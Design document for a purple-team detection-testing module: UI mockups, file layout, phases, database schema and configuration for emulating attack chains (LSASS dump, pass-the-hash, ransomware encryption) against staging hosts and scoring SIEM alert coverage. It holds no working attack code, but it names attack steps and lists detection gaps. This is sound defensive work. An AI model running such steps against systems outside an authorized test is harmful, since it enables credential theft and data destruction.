│  │  RECOMMENDATIONS (3)                                         ⚙ Dismiss    │    │
│  │                                                                           │    │
│  │  ┌───🔴 CRITICAL──────────────────────────────────────────────────────┐  │    │
│  │  │ No detection for ransomware file rename pattern (T1486)            │  │    │
│  │  │ Step executed successfully but zero alerts fired. SIEM has no      │  │    │
│  │  │ rule matching '.locked' file extensions.                           │  │    │
│  │  │                                                                    │  │    │
│  │  │  [▼ View Rule Template]  [Create Rule from Template →]             │  │    │
│  │  └────────────────────────────────────────────────────────────────────┘  │    │
│  │                                                                           │    │
│  │  ┌───🔴 CRITICAL──────────────────────────────────────────────────────┐  │    │
│  │  │ No detection for large-scale file encryption (T1486)               │  │    │
│  │  │ High-frequency file modifications with entropy changes not         │  │    │
│  │  │ detected. Consider adding aggregation rule.                        │  │    │
│  │  │                                                                    │  │    │
│  │  │  [▼ View Rule Template]  [Create Rule from Template →]             │  │    │
│  │  └────────────────────────────────────────────────────────────────────┘  │    │
│  │                                                                           │    │
│  │  ┌───🟡 MEDIUM────────────────────────────────────────────────────────┐  │    │
│  │  │ Severity mismatch: 'Suspicious File Written to Temp' (T1003.001)   │  │    │
│  │  │ Expected 'medium', got 'low'. Rule severity mapping may need       │  │    │
│  │  │ adjustment for lsass.dmp writes to Temp.                           │  │    │
│  │  │                                                                    │  │    │
│  │  │  [Dismiss]  [Adjust Rule Severity →]                               │  │    │
│  │  └────────────────────────────────────────────────────────────────────┘  │    │
│  └──────────────────────────────────────────────────────────────────────────┘    │
│                                                                                   │
│  ┌──────────────────────────────────────────────────────────────────────────┐    │
│  │  CAMPAIGN HISTORY                                            [+ New]     │    │
│  │                                                                           │    │
│  │  ┌───────┬───────────────┬──────────┬──────────┬────────┬──────────────┐ │    │
│  │  │ Name  │ Date Ran      │ TTPs     │ Coverage │Trend   │ Actions      │ │    │
│  │  ├───────┼───────────────┼──────────┼──────────┼────────┼──────────────┤ │    │
│  │  │ FIN7  │ May 22, 2026  │ 5        │ 83.7%    │ ▲+12.3 │ [View] [Rerun]│ │    │
│  │  │ Drill │ 14:30 UTC     │          │          │        │              │ │    │
│  │  ├───────┼───────────────┼──────────┼──────────┼────────┼──────────────┤ │    │
│  │  │ LSASS │ May 15, 2026  │ 3        │ 66.7%    │ ▲+8.5  │ [View] [Rerun]│ │    │
│  │  │ Hunt  │ 09:15 UTC     │          │          │        │              │ │    │
│  │  ├───────┼───────────────┼──────────┼──────────┼────────┼──────────────┤ │    │
│  │  │ Web   │ May  1, 2026  │ 4        │ 50.0%    │ ▼-5.2  │ [View] [Rerun]│ │    │
│  │  │ Shell │ 11:00 UTC     │          │          │        │              │ │    │
│  │  ├───────┼───────────────┼──────────┼──────────┼────────┼──────────────┤ │    │
│  │  │ C2    │ Apr 15, 2026  │ 6        │ 55.2%    │ ▲+2.1  │ [View] [Rerun]│ │    │
│  │  │ Tunnl │ 16:45 UTC     │          │          │        │              │ │    │
│  │  └───────┴───────────────┴──────────┴──────────┴────────┴──────────────┘ │    │
│  │                                                                           │    │
│  │  ┌────────────────────────────────────────────────────────────────────┐   │    │
│  │  │                                                          [1–4 of 12]│ ▶ │   │    │
│  │  └────────────────────────────────────────────────────────────────────┘   │    │
│  └──────────────────────────────────────────────────────────────────────────┘    │
└──────────────────────────────────────────────────────────────────────────────────┘
```

### Page: `/purple-team/campaigns/new` — Campaign Builder

```
┌──────────────────────────────────────────────────────────────────────────────────┐
│  threatPulse  │  Purple Team  │  New Campaign                    [Cancel] [Save] │
│  ─────────────────────────────────────────────────────────────────────────────── │
│                                                                                   │
│  ┌──────────────────────────────────────────────────────────────────────────┐    │
│  │  CAMPAIGN DETAILS                                                         │    │
│  │                                                                           │    │
│  │  Name:       [FIN7-Style Ransomware Drill                          ]     │    │
│  │  Description:[Emulates FIN7 TTP chain from spearphish to encrypt    ]     │    │
│  │  Target:     [staging ⬇]  Hosts: [win10-quest-01, srv-dc-01, ...]        │    │
│  │  Schedule:   [◎ Now  ○ Cron: ──────────  ○ Delay:  ──h ──m  ]          │    │
│  │  On Failure: [◎ Stop  ○ Continue  ○ Retry (3x)  ]                      │    │
│  └──────────────────────────────────────────────────────────────────────────┘    │
│                                                                                   │
│  ┌──────────────────────────────────────────────────────────────────────────┐    │
│  │  ATTACK STEPS (5)                                    [+ Add Step] [Import]│    │
│  │                                                                           │    │
│  │  ┌────┬──────────────────────────┬────────────┬─────────┬──────────────┐ │    │
│  │  │ #  │ Technique                │ Executor   │ Status  │  ⋮           │ │    │
│  │  ├────┼──────────────────────────┼────────────┼─────────┼──────────────┤ │    │
│  │  │ 1  │ T1566.001 Spearphish Att │ Caldera    │ ✅ Done │  ✎ 🗑 ⬆ ⬇   │ │    │
│  │  │ 2  │ T1059.001 PowerShell     │ Caldera    │ ✅ Done │  ✎ 🗑 ⬆ ⬇   │ │    │
│  │  │ 3  │ T1003.001 LSASS Dump     │ Caldera    │ ✅ Done │  ✎ 🗑 ⬆ ⬇   │ │    │
│  │  │ 4  │ T1550.002 Pass-the-Hash  │ Caldera    │ ✅ Done │  ✎ 🗑 ⬆ ⬇   │ │    │
│  │  │ 5  │ T1486 Ransomware Encrypt │ Custom     │ ✅ Done │  ✎ 🗑 ⬆ ⬇   │ │    │
│  │  └────┴──────────────────────────┴────────────┴─────────┴──────────────┘ │    │
│  └──────────────────────────────────────────────────────────────────────────┘    │
│                                                                                   │
│  ┌──────────────────────────────────────────────────────────────────────────┐    │
│  │  STEP EDITOR:  T1486 - Data Encrypted for Impact           [Back to list] │    │
│  │                                                                           │    │
│  │  TTP ID: [T1486                    ]  ⚙ [Browse MITRE ATT&CK]            │    │
│  │  Executor: [Custom ⬇]  Plugin: [ransomware-simulator ⬇]                  │    │
│  │  Depends on: [✔ step-004 ☐ step-003 ☐ step-002 ☐ step-001]              │    │
│  │                                                                           │    │
│  │  ┌─ PARAMS (JSON) ─────────────────────────────────────────────────────┐  │    │
│  │  │ {                                                                   │  │    │
│  │  │   "binary_source": "s3://threatpulse-purple/bin/ransom-sim.exe",   │  │    │
│  │  │   "target_paths": ["\\\\srv-dc-01\\C$\\TestData\\"],              │  │    │
│  │  │   "file_extensions": [".docx", ".xlsx", ".pdf"],                   │  │    │
│  │  │   "encryption_key": "test-key-do-not-use-in-prod",                 │  │    │
│  │  │   "dry_run": true                                                   │  │    │
│  │  │ }                                                                   │  │    │
│  │  └────────────────────────────────────────────────────────────────────┘  │    │
│  │                                                                           │    │
│  │  ┌─ EXPECTED ALERTS (3) ─────────────────────────────────────────────┐   │    │
│  │  │ Rule Name                             Severity   Max Lat (s)       │   │    │
│  │  │ [Ransomware File Rename Pattern  ]    [critical ⬇] [ 10 ]          │   │    │
│  │  │ [Large-Scale File Encryption     ]    [critical ⬇] [ 30 ]          │   │    │
│  │  │ [Ransomware Readme Dropped       ]    [high     ⬇] [ 60 ]          │   │    │
│  │  │                                                                     │   │    │
│  │  │                                   [+ Add Expected Alert]            │   │    │
│  │  └─────────────────────────────────────────────────────────────────────┘  │    │
│  └──────────────────────────────────────────────────────────────────────────┘    │
└──────────────────────────────────────────────────────────────────────────────────┘
```

### React Component Tree

```
pages/
  PurpleTeamPage.tsx              ← /purple-team
  PurpleTeamCampaignNew.tsx       ← /purple-team/campaigns/new
  PurpleTeamCampaignDetail.tsx    ← /purple-team/campaigns/:id

components/purple-team/
  CoverageBar.tsx                 ← Animated horizontal bar with percentage + trend arrow
  CoverageSummaryCards.tsx        ← 4-card row: Tested, Detected, Missed, Avg Latency
  AttackHeatmapTable.tsx          ← MITRE ATT&CK 14×N matrix with color-coded cells
  TechniqueRow.tsx                ← Single heatmap cell with tooltip drilldown
  RecommendationsList.tsx         ← Ordered list with severity badges, expandable templates
  RecommendationCard.tsx          ← Single recommendation with rule template viewer
  CampaignHistoryTable.tsx        ← Paginated sortable table with trend sparklines
  CampaignBuilderForm.tsx         ← Metadata + target + schedule form section
  StepListEditor.tsx              ← Drag-reorderable step list with status indicators
  StepEditorPanel.tsx             ← TTP selector, executor config, expected alerts editor
  AlertExpectationEditor.tsx      ← Inline rule name + severity + latency editor
  RuleTemplatePreview.tsx         ← Syntax-highlighted SIEM query with copy/import
```

---

## 7. File Manifest

```
backend/
  security-orchestrator/
    purple-team/
      __init__.py
      main.py                              ← FastAPI router: /api/purple/*
      schemas.py                           ← Pydantic models for campaigns, reports, requests
      deps.py                              ← Dependency injection (db session, SIEM client, etc.)

      models/
        __init__.py
        campaign.py                        ← SQLAlchemy: campaigns table
        campaign_step.py                   ← SQLAlchemy: campaign_steps table
        campaign_execution.py              ← SQLAlchemy: campaign_executions table
        campaign_report.py                 ← SQLAlchemy: campaign_reports table

      campaign/
        __init__.py
        builder.py                         ← CampaignBuilder: validate, persist, return campaign
        scheduler.py                       ← CampaignScheduler: manage execution queue
        executor.py                        ← CampaignExecutor: orchestrate step execution

      executors/
        __init__.py
        base.py                            ← Abstract base: AttackExecutor
        caldera_executor.py                ← Caldera REST API integration
        atomic_executor.py                 ← Local Atomic Red Team execution
        custom_executor.py                 ← Pluggable custom executor (SSH/Ansible/Docker)
        manual_executor.py                 ← Webhook receiver for analyst-manual steps

      coverage/
        __init__.py
        siem_query_builder.py              ← Resolve rule_name → SIEM queries per platform
        siem_executor.py                   ← Execute queries against configured SIEM backend
        coverage_analyzer.py               ← Core analysis: match alerts, compute metrics
        trend_calculator.py                ← Historical trend computation

      report/
        __init__.py
        report_builder.py                  ← Assemble report JSON from analysis results
        recommendation_engine.py           ← Generate recommendations + rule templates
        notification.py                    ← Slack/email/alert dispatch

      templates/
        __init__.py
        rule_templates.py                  ← Pre-built SIEM rule template snippets
        campaign_templates.py              ← Pre-built campaign definitions (FIN7, etc.)

frontend/
  src/
    pages/
      PurpleTeamPage.tsx
      PurpleTeamCampaignNew.tsx
      PurpleTeamCampaignDetail.tsx

    components/
      purple-team/
        CoverageBar.tsx
        CoverageSummaryCards.tsx
        AttackHeatmapTable.tsx
        TechniqueRow.tsx
        RecommendationsList.tsx
        RecommendationCard.tsx
        CampaignHistoryTable.tsx
        CampaignBuilderForm.tsx
        StepListEditor.tsx
        StepEditorPanel.tsx
        AlertExpectationEditor.tsx
        RuleTemplatePreview.tsx

    hooks/
      usePurpleCampaigns.ts                  ← fetchCampaigns, fetchReport, createCampaign
      useCampaignRunner.ts                   ← startCampaign, abortCampaign, pollStatus
      useCoverageReport.ts                   ← fetchReport, pollReport

    api/
      purpleTeamApi.ts                      ← API client functions

    types/
      purpleTeam.ts                         ← TypeScript interfaces for all entities

infra/
  terraform/
    modules/
      purple-team/
        main.tf                             ← IAM roles, ECS task def, secrets
        outputs.tf
        variables.tf

  docker/
    Dockerfile.purple-team                   ← Python 3.11 slim + caldera client libs

tests/
  backend/
    purple-team/
      test_campaign_builder.py
      test_campaign_scheduler.py
      test_campaign_executor.py
      test_siem_query_builder.py
      test_siem_executor.py
      test_coverage_analyzer.py
      test_trend_calculator.py
      test_report_builder.py
      test_recommendation_engine.py
      test_notification.py
      test_api_endpoints.py
      test_full_e2e.py                      ← Full campaign lifecycle test with mock SIEM

  frontend/
    PurpleTeamPage.test.tsx
    CoverageBar.test.tsx
    AttackHeatmapTable.test.tsx
    RecommendationsList.test.tsx
    CampaignHistoryTable.test.tsx
    CampaignBuilderForm.test.tsx
    StepEditorPanel.test.tsx
```

---

## 8. Implementation Phases

### Phase 1 — Core Engine (Week 1–2)

**Goal:** Campaign definition, execution, and basic coverage analysis work end-to-end.

| Task | Files | Description |
|------|-------|-------------|
| 1.1 | `backend/security-orchestrator/purple-team/models/*` | SQLAlchemy models: campaigns, campaign_steps, campaign_executions, campaign_reports. Alembic migration. |
| 1.2 | `campaign/builder.py`, `schemas.py` | CampaignBuilder validates & persists campaign JSON. Pydantic schemas for all entities. |
| 1.3 | `campaign/scheduler.py`, `campaign/executor.py` | Scheduler manages execution queue. Executor iterates steps respecting depends_on DAG. |
| 1.4 | `executors/*` | Implement all 4 executors (Caldera, Atomic, Custom, Manual). Abstract base pattern. |
| 1.5 | `coverage/siem_query_builder.py`, `coverage/siem_executor.py` | OpenSearch query building and execution. Time-window logic. |
| 1.6 | `coverage/coverage_analyzer.py` | Core match/score/latency algorithm. |
| 1.7 | `report/report_builder.py` | Assemble report JSON. |
| 1.8 | `main.py` | FastAPI router: POST/GET campaigns, GET report (basic). |
| 1.9 | `tests/*` | Unit + integration tests for all Phase 1 modules. Mock SIEM responses. |

**Deliverable:** Purple Team API functional. Can POST a campaign JSON, execute steps (with mock executor in test mode), query mock SIEM, return coverage report.

---

### Phase 2 — Analysis & Reporting (Week 3–4)

**Goal:** Full coverage analysis, trend tracking, recommendations engine.

| Task | Files | Description |
|------|-------|-------------|
| 2.1 | `coverage/trend_calculator.py` | Historical comparison across campaign runs by tactic set. Compute direction + delta. |
| 2.2 | `report/recommendation_engine.py` | Categorize gaps (missing/latency/severity/FP). Generate rule templates for missing detection categories. |
| 2.3 | `report/notification.py` | Slack webhook dispatcher, email PDF attachment, coverage threshold alerts. |
| 2.4 | `templates/rule_templates.py` | Pre-built SIEM query templates for common TTPs (initial-access, execution, persistence, etc.) |
| 2.5 | `templates/campaign_templates.py` | Pre-built campaigns: FIN7, Conti, LockBit, APT29, Cobalt Strike basics. |
| 2.6 | API expansion | Add paginated campaign history, per-tactic drilldown, recommendations dismiss endpoint. |
| 2.7 | Tests | Trend, recommendation, notification tests. |

**Deliverable:** Full coverage reports with trend, actionable recommendations, and one-click rule templates. Slack notifications on completion.

---

### Phase 3 — Frontend (Week 5–6)

**Goal:** Full `/purple-team` UI with campaign builder, coverage heatmap, recommendations, history.

| Task | Files | Description |
|------|-------|-------------|
| 3.1 | `PurpleTeamPage.tsx` + child components | Coverage bar, summary cards, heatmap table, recommendations list. Hook into API. |
| 3.2 | `PurpleTeamCampaignNew.tsx` + child components | Campaign builder wizard: metadata form, step list editor, step editor panel with TTP browser. |
| 3.3 | `PurpleTeamCampaignDetail.tsx` | Single-campaign view: full report, step-by-step execution timeline, per-step alert detail. |
| 3.4 | `components/purple-team/*` | All UI components. Heatmap color-coding, drag-reorder steps, inline JSON editor. |
| 3.5 | `api/purpleTeamApi.ts`, `types/purpleTeam.ts` | API client with TypeScript types. |
| 3.6 | `hooks/*` | React Query hooks for campaign CRUD, runner polling, report fetching. |
| 3.7 | Integration tests | Cypress E2E: create campaign → execute → view report → apply recommendation. |

**Deliverable:** Fully functional purple team UI. Analyst can create, run, and review campaigns without touching the API.

---

### Phase 4 — Hardening & Scale (Week 7–8)

**Goal:** Production readiness: auth, RBAC, performance, multi-SIEM, sandbox gating.

| Task | Files | Description |
|------|-------|-------------|
| 4.1 | RBAC | `viewer`, `operator`, `admin` roles for purple team endpoints. Operator can run; viewer read-only; admin manages templates. |
| 4.2 | Multi-SIEM | Extend `siem_query_builder.py` and `siem_executor.py` with Splunk SPL, Azure Sentinel KQL backends. Backend auto-detection from org config. |
| 4.3 | Sandbox gating | Validate `target_environment` against approved staging ranges. Block execution on production. Cloud tagging enforcement. |
| 4.4 | Performance | Indexed SIEM queries (optimize time range). Cached MITRE ATT&CK metadata. Paginated history reports. Rate-limited step execution. |
| 4.5 | Alert cleanup | Optional auto-close of test alerts generated by campaigns. Tag all test alerts with `purple_team:camp-012` for filtering. |
| 4.6 | Infrastructure | Dockerfile, ECS task definition, IAM roles, secrets manager for Caldera credentials. |
| 4.7 | Docs | README, campaign authoring guide, executor plugin development guide. |

**Deliverable:** Production-ready purple team module with RBAC, multi-SIEM support, and sandbox safety guarantees.

---

## Database Schema

```sql
-- campaigns
CREATE TABLE campaigns (
    campaign_id     UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    name            VARCHAR(255) NOT NULL,
    description     TEXT,
    created_by      VARCHAR(128) NOT NULL,
    status          VARCHAR(32) NOT NULL DEFAULT 'draft',
                    -- draft | queued | running | completed | aborted | failed
    target_env      JSONB NOT NULL,
    schedule        JSONB NOT NULL DEFAULT '{"type": "immediate"}',
    failure_mode    VARCHAR(32) NOT NULL DEFAULT 'continue-on-fail',
    detection_slack_seconds INT NOT NULL DEFAULT 120,
    created_at      TIMESTAMPTZ NOT NULL DEFAULT NOW(),
    updated_at      TIMESTAMPTZ NOT NULL DEFAULT NOW()
);

CREATE INDEX idx_campaigns_status ON campaigns(status);
CREATE INDEX idx_campaigns_created_by ON campaigns(created_by);

-- campaign_steps
CREATE TABLE campaign_steps (
    step_id         UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    campaign_id     UUID NOT NULL REFERENCES campaigns(campaign_id) ON DELETE CASCADE,
    step_ref        VARCHAR(64) NOT NULL,  -- user-defined: "step-001"
    description     TEXT,
    ttp_id          VARCHAR(32) NOT NULL,
    tactic          VARCHAR(64) NOT NULL,
    platforms       JSONB NOT NULL DEFAULT '["windows"]',
    executor        VARCHAR(32) NOT NULL,
    ability_id      VARCHAR(128),
    executor_plugin VARCHAR(128),
    params          JSONB NOT NULL DEFAULT '{}',
    depends_on      JSONB NOT NULL DEFAULT '[]',  -- array of step_ref values
    expected_alerts JSONB NOT NULL DEFAULT '[]',
    sort_order      INT NOT NULL DEFAULT 0,

    UNIQUE(campaign_id, step_ref)
);

CREATE INDEX idx_campaign_steps_campaign ON campaign_steps(campaign_id);
CREATE INDEX idx_campaign_steps_ttp ON campaign_steps(ttp_id);

-- campaign_executions
CREATE TABLE campaign_executions (
    execution_id    UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    campaign_id     UUID NOT NULL REFERENCES campaigns(campaign_id) ON DELETE CASCADE,
    step_id         UUID NOT NULL REFERENCES campaign_steps(step_id) ON DELETE CASCADE,
    status          VARCHAR(32) NOT NULL DEFAULT 'pending',
                    -- pending | running | succeeded | failed | skipped | aborted
    started_at      TIMESTAMPTZ,
    finished_at     TIMESTAMPTZ,
    result          JSONB,  -- executor output: stdout, stderr, exit_code, pid, artifacts
    error_message   TEXT,
    retry_of        UUID REFERENCES campaign_executions(execution_id)
);

CREATE INDEX idx_campaign_executions_campaign ON campaign_executions(campaign_id);
CREATE INDEX idx_campaign_executions_step ON campaign_executions(step_id);

-- campaign_reports
CREATE TABLE campaign_reports (
    report_id       UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    campaign_id     UUID NOT NULL REFERENCES campaigns(campaign_id) ON DELETE CASCADE,
    overall_coverage DECIMAL(5,2) NOT NULL,
    trend           JSONB,
    summary         JSONB NOT NULL,
    techniques      JSONB NOT NULL,
    tactic_coverage JSONB NOT NULL,
    recommendations JSONB NOT NULL DEFAULT '[]',
    generated_at    TIMESTAMPTZ NOT NULL DEFAULT NOW()
);

CREATE INDEX idx_campaign_reports_campaign ON campaign_reports(campaign_id);
CREATE INDEX idx_campaign_reports_generated ON campaign_reports(generated_at DESC);
```

---

## Testing Strategy

### Unit Tests
- `test_campaign_builder.py` — Validate campaign JSON parsing, schema validation, duplicate step detection, circular dependency detection
- `test_coverage_analyzer.py` — Detection match logic with controlled mock SIEM responses; edge cases: zero alerts, partial matches, latency SLA
- `test_trend_calculator.py` — Trend direction computation with 1, 2, N historical reports; empty history
- `test_siem_query_builder.py` — Query generation for all 3 backends (OpenSearch, Splunk, KQL); time window boundary conditions
- `test_executors` — Each executor with mock transport; error handling, timeout, retry

### Integration Tests
- `test_full_e2e.py` — Full lifecycle: create campaign → schedule → execute → query SIEM → generate report → verify recommendations
- `test_api_endpoints.py` — All API routes with auth, pagination, error responses, status code validation

### Frontend Tests
- Component unit tests for each of the 13 components (render states, loading, empty, error)
- Cypress E2E: campaign creation flow, report viewing, heatmap interaction, recommendation apply flow

---

## Configuration

```yaml
# config/purple-team.yaml
purple_team:
  enabled: true
  sandbox_only: true  # Block execution on production targets
  max_concurrent_steps: 3
  default_slack_seconds: 120
  
  siem:
    backend: opensearch  # opensearch | splunk | sentinel
    opensearch:
      hosts: ["https://opensearch:9200"]
      index_pattern: "threatpulse-alerts-*"
    splunk:
      host: "https://splunk-hec:8088"
      token: "${SPLUNK_HEC_TOKEN}"
      index: "main"
    sentinel:
      workspace_id: "${SENTINEL_WORKSPACE_ID}"
      tenant_id: "${AZURE_TENANT_ID}"
  
  executors:
    caldera:
      api_url: "http://caldera:8888"
      api_key: "${CALDERA_API_KEY}"
      default_group: "purple-team"
    atomic:
      temp_dir: "/tmp/atomic-red-team"
      docker_image: "atomic-red-team:latest"
    custom:
      allowed_plugins: ["ransomware-simulator", "c2-tester"]
  
  notifications:
    slack:
      webhook_url: "${SLACK_PURPLE_WEBHOOK}"
      channel: "#soc-purple"
    coverage_threshold:
      warning: 70.0
      critical: 50.0
```

---

*Last Updated: May 22, 2026*
